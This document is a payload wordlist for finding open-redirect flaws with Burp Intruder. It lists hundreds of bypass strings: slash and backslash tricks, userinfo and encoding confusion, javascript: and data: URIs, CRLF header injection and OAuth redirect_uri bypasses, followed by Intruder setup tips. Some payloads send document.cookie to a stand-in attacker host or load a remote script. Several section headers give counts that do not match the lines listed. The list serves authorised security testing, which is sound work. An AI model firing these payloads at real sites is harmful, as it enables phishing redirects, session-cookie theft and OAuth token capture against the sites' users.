Replace `evil.example` and `COLLABORATOR_DOMAIN` with your own test domain or OAST listener.
---

## 1. Basic Direct Redirects (15)

```text
https://evil.example
http://evil.example
//evil.example
///evil.example
////evil.example
https://evil.example/
http://evil.example/
//evil.example/
///evil.example/
////evil.example/
evil.example
evil.example/
@evil.example
https:evil.example
http:evil.example
```

---

## 2. Protocol-Relative and Slash Manipulation (25)

```text
//evil.example
//evil.example/
///evil.example
///evil.example/
////evil.example
////evil.example/
/\/evil.example
/\/\/evil.example
\/evil.example
\/\/evil.example
/\evil.example
\\evil.example
\/\evil.example
/ /evil.example
/%09/evil.example
/%2f/evil.example
/%5c/evil.example
//%09evil.example
//%2fevil.example
//%5cevil.example
////%09evil.example
////%2fevil.example
////%5cevil.example
/https://evil.example
/http://evil.example
//https://evil.example
//http://evil.example
///https://evil.example
///http://evil.example
////https://evil.example
////http://evil.example
https:///evil.example
http:///evil.example
https:////evil.example
http:////evil.example
/https:evil.example
/http:evil.example
//https:evil.example
//http:evil.example
```

---

## 3. Backslash Tricks and Parser Differentials (20)

```text
/\evil.example
\/\/evil.example
\evil.example
https://evil.example\@target.example
https://target.example\@evil.example
https://target.example\evil.example
https://evil.example\@victim.com
\https://evil.example
\http://evil.example
/\/https://evil.example
/\/http://evil.example
\/https://evil.example
\/http://evil.example
https://target.example%5C@evil.example
https://evil.example%5C@target.example
https://target.example%5c.evil.example
/\evil.example/%2e%2e
\/evil.example/%2e%2e
\evil.example%2f..
https://evil.example%5C%5Ctarget.example
```

---

## 4. At-Sign / Userinfo Confusion (25)

```text
https://target.example@evil.example
http://target.example@evil.example
//target.example@evil.example
https://www.target.example@evil.example
http://www.target.example@evil.example
//www.target.example@evil.example
https://evil.example@target.example
http://evil.example@target.example
//evil.example@target.example
https://evil.example@victim.com
http://evil.example@victim.com
//evil.example@victim.com
https://victim.com@evil.example
http://victim.com@evil.example
//victim.com@evil.example
https://target.example%40evil.example
http://target.example%40evil.example
//target.example%40evil.example
https://target.example:password@evil.example
https://target.example:@evil.example
https://target.example:80@evil.example
//target.example:80@evil.example
https://target.example[@evil.example
https://target.example%5B@evil.example
https://target.example]@evil.example
```

---

## 5. Domain Confusion and Subdomain Bypass (30)

```text
https://evil.example.target.example
http://evil.example.target.example
//evil.example.target.example
https://evil.example?target.example
http://evil.example?target.example
https://evil.example#target.example
https://evil.example/target.example
https://evil.example/path?target.example
https://evil.example/path#target.example
http://evil.example/www.target.example
http://evil.example?target.example
https://target.example.evil.example
http://target.example.evil.example
//target.example.evil.example
https://target.example-evil.example
https://target.exampleevil.example
https://evil-target.example
https://eviltarget.example
https://target.example%2e.evil.example
https://target.example%2eevil.example
https://target.example。evil.example
https://evil.example%2e.target.example
https://evil.example%E3%80%82target.example
https://target.example..evil.example
https://target.example.evil.example/
https://evil.example%00.target.example
https://evil.example%00@target.example
https://evil.example%00target.example
https://target.example%00.evil.example
https://evil.example;target.example
//evil.example;target.example
```

---

## 6. Encoding Bypass: Single, Double, Triple (40)

```text
https:%2f%2fevil.example
https:%2F%2Fevil.example
https:%252f%252fevil.example
https:%252F%252Fevil.example
%68%74%74%70%73%3a%2f%2fevil.example
%68%74%74%70%73%3a%2f%2f%65%76%69%6c%2e%63%6f%6d
%2f%2fevil.example
%2F%2Fevil.example
%252f%252fevil.example
%252F%252Fevil.example
%25252f%25252fevil.example
//evil%00.example
//evil%E3%80%82example
//evil%00.com
//evil.com%00
//evil.com%00/
//evil.com%0D%0A
//evil.com%0A
//evil.com%09
//evil.com%2F..
//evil.com%5C..
//evil.com%252f..
//evil.com%252F..
//evil.com%252e%252e
//evil.com%252E%252E
//evil.com%u2215
//evil.com%u2216
//evil.com//..
//evil.com//./
//evil.com///..
//evil.com////..
//evil.com%23@victim.com
//victim.com%23@evil.com
https://evil.com%23@victim.com
http://evil.com%23@victim.com
//evil.com%23@victim.com
//evil.com%2f..
//evil.com%2f..;
//evil.com%2f%2e%2e
//evil.com%2f%2e%2e;
```

---

## 7. Scheme Confusion and Dangerous Protocols (30)

```text
https:evil.example
http:evil.example
https:/evil.example
http:/evil.example
https:///evil.example
http:///evil.example
javascript:alert(1)
javascript:alert('XSS')
javascript:confirm(1)
javascript:prompt(1)
javascript://evil.example
javascript://evil.example%0Aalert(1)
javascript://evil.example%250Aalert(1)
javascript://target.example/%0d%0aalert(1)
javascript://https://evil.example/?z=%0Aalert(1)
javascript:document.location='https://evil.example/'+document.cookie
javascript:fetch('https://evil.example/'+document.cookie)
javascript:eval('var a=document.createElement(\'script\');a.src=\'https://evil.example\';document.body.appendChild(a)')
data:text/html,<script>alert(1)</script>
data:text/html,<script>window.location='https://evil.example'</script>
data:text/html,<script>location='https://evil.example'</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
data:text/html;charset=utf-8,<script>alert(1)</script>
java%09script:alert(1)
java%0dscript:alert(1)
javascripT://anything%0D%0A%0D%0Awindow.alert(document.cookie)
jaVAscript://whitelisted.com//%0d%0aalert(1);//
javascript://whitelisted.com?
```

---

## 8. Null Byte, Control Characters, and Whitespace (20)

```text
//evil.example%00
//evil.example%00/
%0D%0A//evil.example
%0A//evil.example
%00//evil.example
https://evil.example%00
http://evil.example%00
https://evil.example%00.target.example
https://evil.example%00@target.example
https://evil.example%0D%0A
https://evil.example%0A
https://evil.example%09
//evil.example%09
//evil.example%20
//evil.example%0b
//evil.example%0c
//evil.example%0d
//evil.example%0a
https://evil.example%09/
https://evil.example%20/
```

---

## 9. IPv4 / IPv6 / Loopback Variations (25)

```text
127.0.0.1
127.1
2130706433
0x7f000001
017700000001
[::1]
[0:0:0:0:0:0:0:1]
[::ffff:127.0.0.1]
localhost
localhost.
LOCALHOST
127.0.0.1.
lvh.me
sslip.io
127.0.0.1.sslip.io
traefik.me
localtest.me
https://127.0.0.1
https://127.1
https://2130706433
https://0x7f000001
https://[::1]
https://localhost
https://127.0.0.1@evil.example
https://localhost@evil.example
```

---

## 10. OAuth / SSO `redirect_uri` Bypasses (35)

```text
https://target.example/oauth-callback/../evil.example
https://target.example/callback/../evil.example
https://target.example/auth/../evil.example
https://target.example/oauth/../evil.example
https://target.example/redirect/../evil.example
https://target.example/..%2fevil.example
https://target.example/%2e%2e/evil.example
https://target.example/%2e%2e%2fevil.example
https://target.example/%2f..%2fevil.example
https://target.example%2f..%2fevil.example
https://target.example/oauth?next=https://evil.example
https://target.example/oauth?redirect=https://evil.example
https://target.example/oauth?return_to=https://evil.example
https://target.example/oauth?redirect_uri=https://evil.example
https://target.example/callback?path=https://evil.example
https://target.example/callback?next=https://evil.example
https://target.example/callback?url=https://evil.example
https://target.example/callback?goto=https://evil.example
https://target.example/callback?continue=https://evil.example
https://target.example/callback?dest=https://evil.example
https://target.example/callback?destination=https://evil.example
https://target.example/callback?target=https://evil.example
https://target.example/callback?to=https://evil.example
https://target.example/callback?out=https://evil.example
https://target.example/callback?view=https://evil.example
https://target.example/callback?go=https://evil.example
https://target.example/callback?forward=https://evil.example
https://target.example/callback?rurl=https://evil.example
https://target.example/callback?redir=https://evil.example
https://target.example/callback?redirect_url=https://evil.example
https://target.example/callback?return=https://evil.example
https://target.example/callback?returnTo=https://evil.example
https://target.example/callback?checkout_url=https://evil.example
https://target.example/callback?image_url=https://evil.example
https://target.example/callback?ref=https://evil.example
```

---

## 11. Case Mutation and Keyword Splitting (15)

```text
HTTPS://evil.example
Https://evil.example
hTTpS://evil.example
HTTP://evil.example
HtTp://evil.example
Https:evil.example
HTTPS:evil.example
//EVIL.EXAMPLE
//Evil.Example
//eViL.eXaMpLe
javaScrIpt:alert(1)
JaVaScRiPt:alert(1)
JAVASCRIPT:alert(1)
HTTPS%3A%2F%2Fevil.example
```

---

## 12. Path Confusion and Traversal (20)

```text
https://target.example/redirect/../../evil.example
https://target.example/redirect/%2e%2e/%2e%2e/evil.example
https://target.example/redirect/%2e%2e%2f%2e%2e%2fevil.example
https://target.example/redirect/..%2f..%2fevil.example
https://target.example/redirect/%2f..%2f..%2fevil.example
https://target.example/redirect/%252e%252e/%252e%252e/evil.example
https://target.example/path/../../../evil.example
https://target.example/path/%2e%2e/%2e%2e/%2e%2e/evil.example
https://target.example/path/%2e%2e%2f%2e%2e%2f%2e%2e%2fevil.example
https://target.example/path/..%2f..%2f..%2fevil.example
https://target.example/redirect?url=../../evil.example
https://target.example/redirect?url=..%2f..%2fevil.example
https://target.example/redirect?url=%2e%2e/%2e%2e/evil.example
https://target.example/redirect?url=%2e%2e%2f%2e%2e%2fevil.example
https://target.example/redirect?next=../../evil.example
https://target.example/redirect?next=..%2f..%2fevil.example
https://target.example/redirect?next=%2e%2e/%2e%2e/evil.example
https://target.example/redirect?goto=../../evil.example
https://target.example/redirect?goto=..%2f..%2fevil.example
https://target.example/redirect?goto=%2e%2e%2f%2e%2e%2fevil.example
```

---

## 13. Fragment Abuse (10)

```text
https://target.example/page#https://evil.example
https://target.example/page#//evil.example
https://target.example/page#///evil.example
https://target.example/page#javascript:alert(1)
https://target.example/page#data:text/html,<script>alert(1)</script>
https://target.example/#https://evil.example
https://target.example/#//evil.example
https://target.example/#javascript:alert(1)
https://target.example/path#https://evil.example?x=1
https://target.example/path#//evil.example?x=1
```

---

## 14. CRLF and Header Injection (10)

```text
%0d%0aLocation:%20https://evil.example
%0d%0aSet-Cookie:%20session=attacker
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>
%0aLocation:%20https://evil.example
%0d%0aX-Forwarded-Host:%20evil.example
%0d%0aHost:%20evil.example
https://evil.example%0d%0aX-Injected: yes
https://evil.example%0aX-Injected: yes
java%0d%0ascript:alert(0)
java%0dscript:alert(0)
```

---

## 15. URL-Encoded Parameter Injection (for common parameter names) (20)

These are full-query payloads, useful if you are fuzzing the entire query string or a specific parameter position.

```text
?url=https://evil.example
?redirect=https://evil.example
?next=https://evil.example
?return_to=https://evil.example
?redirect_uri=https://evil.example
?dest=https://evil.example
?destination=https://evil.example
?goto=https://evil.example
?continue=https://evil.example
?target=https://evil.example
?to=https://evil.example
?out=https://evil.example
?view=https://evil.example
?go=https://evil.example
?rurl=https://evil.example
?redir=https://evil.example
?redirect_url=https://evil.example
?return=https://evil.example
?returnTo=https://evil.example
?checkout_url=https://evil.example
```

Combine any of these parameter names with any payload from sections 1–14. For example:

```text
?next=//evil.example
?url=///evil.example
?redirect=https://target.example@evil.example
?return_to=javascript:alert(1)
```

---

## 16. Combined / Extended Payloads (derived from PayloadsAllTheThings and payload-box) (60)

These are longer, context-specific bypasses extracted from the raw wordlists, including encoded traversal segments, userinfo combinations, and multi-encoding variants.

```text
//google.com/%2f..
//www.whitelisteddomain.tld@google.com/%2f..
///google.com/%2f..
///www.whitelisteddomain.tld@google.com/%2f..
////google.com/%2f..
////www.whitelisteddomain.tld@google.com/%2f..
https://google.com/%2f..
https://www.whitelisteddomain.tld@google.com/%2f..
//www.google.com/%2f%2e%2e
//www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
///www.google.com/%2f%2e%2e
///www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
////www.google.com/%2f%2e%2e
////www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
https://www.google.com/%2f%2e%2e
https://www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
//google.com/
//www.whitelisteddomain.tld@google.com/
///google.com/
///www.whitelisteddomain.tld@google.com/
////google.com/
////www.whitelisteddomain.tld@google.com/
https://google.com/
https://www.whitelisteddomain.tld@google.com/
//google.com//
//www.whitelisteddomain.tld@google.com//
///google.com//
///www.whitelisteddomain.tld@google.com//
////google.com//
////www.whitelisteddomain.tld@google.com//
https://google.com//
https://www.whitelisteddomain.tld@google.com//
//www.google.com/%2e%2e%2f
//www.whitelisteddomain.tld@www.google.com/%2e%2e%2f
///www.google.com/%2e%2e%2f
///www.whitelisteddomain.tld@www.google.com/%2e%2e%2f
////www.google.com/%2e%2e%2f
////www.whitelisteddomain.tld@www.google.com/%2e%2e%2f
https://www.google.com/%2e%2e%2f
https://www.whitelisteddomain.tld@www.google.com/%2e%2e%2f
//https://www.google.com/%2e%2e%2f
//https://www.whitelisteddomain.tld@www.google.com/%2e%2e%2f
///www.google.com/%2e%2e
///www.whitelisteddomain.tld@www.google.com/%2e%2e
////www.google.com/%2e%2e
////www.whitelisteddomain.tld@www.google.com/%2e%2e
https:///www.google.com/%2e%2e
https:///www.whitelisteddomain.tld@www.google.com/%2e%2e
//https:///www.google.com/%2e%2e
//www.whitelisteddomain.tld@https:///www.google.com/%2e%2e
//%09/example.com
//%5cexample.com
///%09/example.com
///%5cexample.com
////%09/example.com
////%5cexample.com
/////example.com
/////example.com/
////\;@example.com
//google%00.com
//google%E3%80%82com
```

---

## 17. Intruder Configuration and Detection Tips

**Load method**  
Save the entire list above (all lines) to a file named `open-redirect-500.txt` and load it via **Intruder → Payloads → Simple list → Load**.

**Grep - Match rules**  
Use these regex patterns to flag potential redirects in Intruder results:

```text
^Location: https?://(?!.*target\.example)
evil\.example
```

**What to look for**  
- A `Location` header containing `evil.example` (server-side redirect).
- A `302`/`301` response with the payload reflected in the header.
- A JSON response containing `{"redirect":"https://evil.example"}` or similar (client-side redirect).
- A `200` response where the payload appears inside a `window.location` assignment or `<meta http-equiv="refresh">`.

**If the first payloads are blocked**  
The raw `payload-box` and `PayloadsAllTheThings` lists contain encoding, userinfo, backslash, and OAuth bypass variants specifically designed to defeat common validators. Work through the categories in order: direct → protocol-relative → userinfo → encoding → scheme confusion → OAuth path traversal. Do not add new domain-confusion payloads until you have confirmed which category the validation logic belongs to.

---

**Sources used for this wordlist**  
- `payload-box/open-redirect-payload-list` — 411 curated payloads.
- `PayloadsAllTheThings/Open Redirect/Intruder` — `Open-Redirect-payloads.txt` and `openredirects.txt`.
- `lonkero_scanner` payload generator categories (protocol-relative, encoding, Unicode, parser differential, backslash, IP address, header injection, OAuth bypass, double encoding, case mutation, path confusion, fragment abuse, data URI, protocol confusion, null byte, userinfo abuse, slash manipulation, domain confusion).
- HackTricks Open Redirect — loopback notations, network-path references, userinfo tricks, backslash parser differentials, OAuth allowlist anti-patterns.
- PortSwigger URL validation bypass cheat sheet (referenced for URL validation bypass patterns applicable to open redirection).
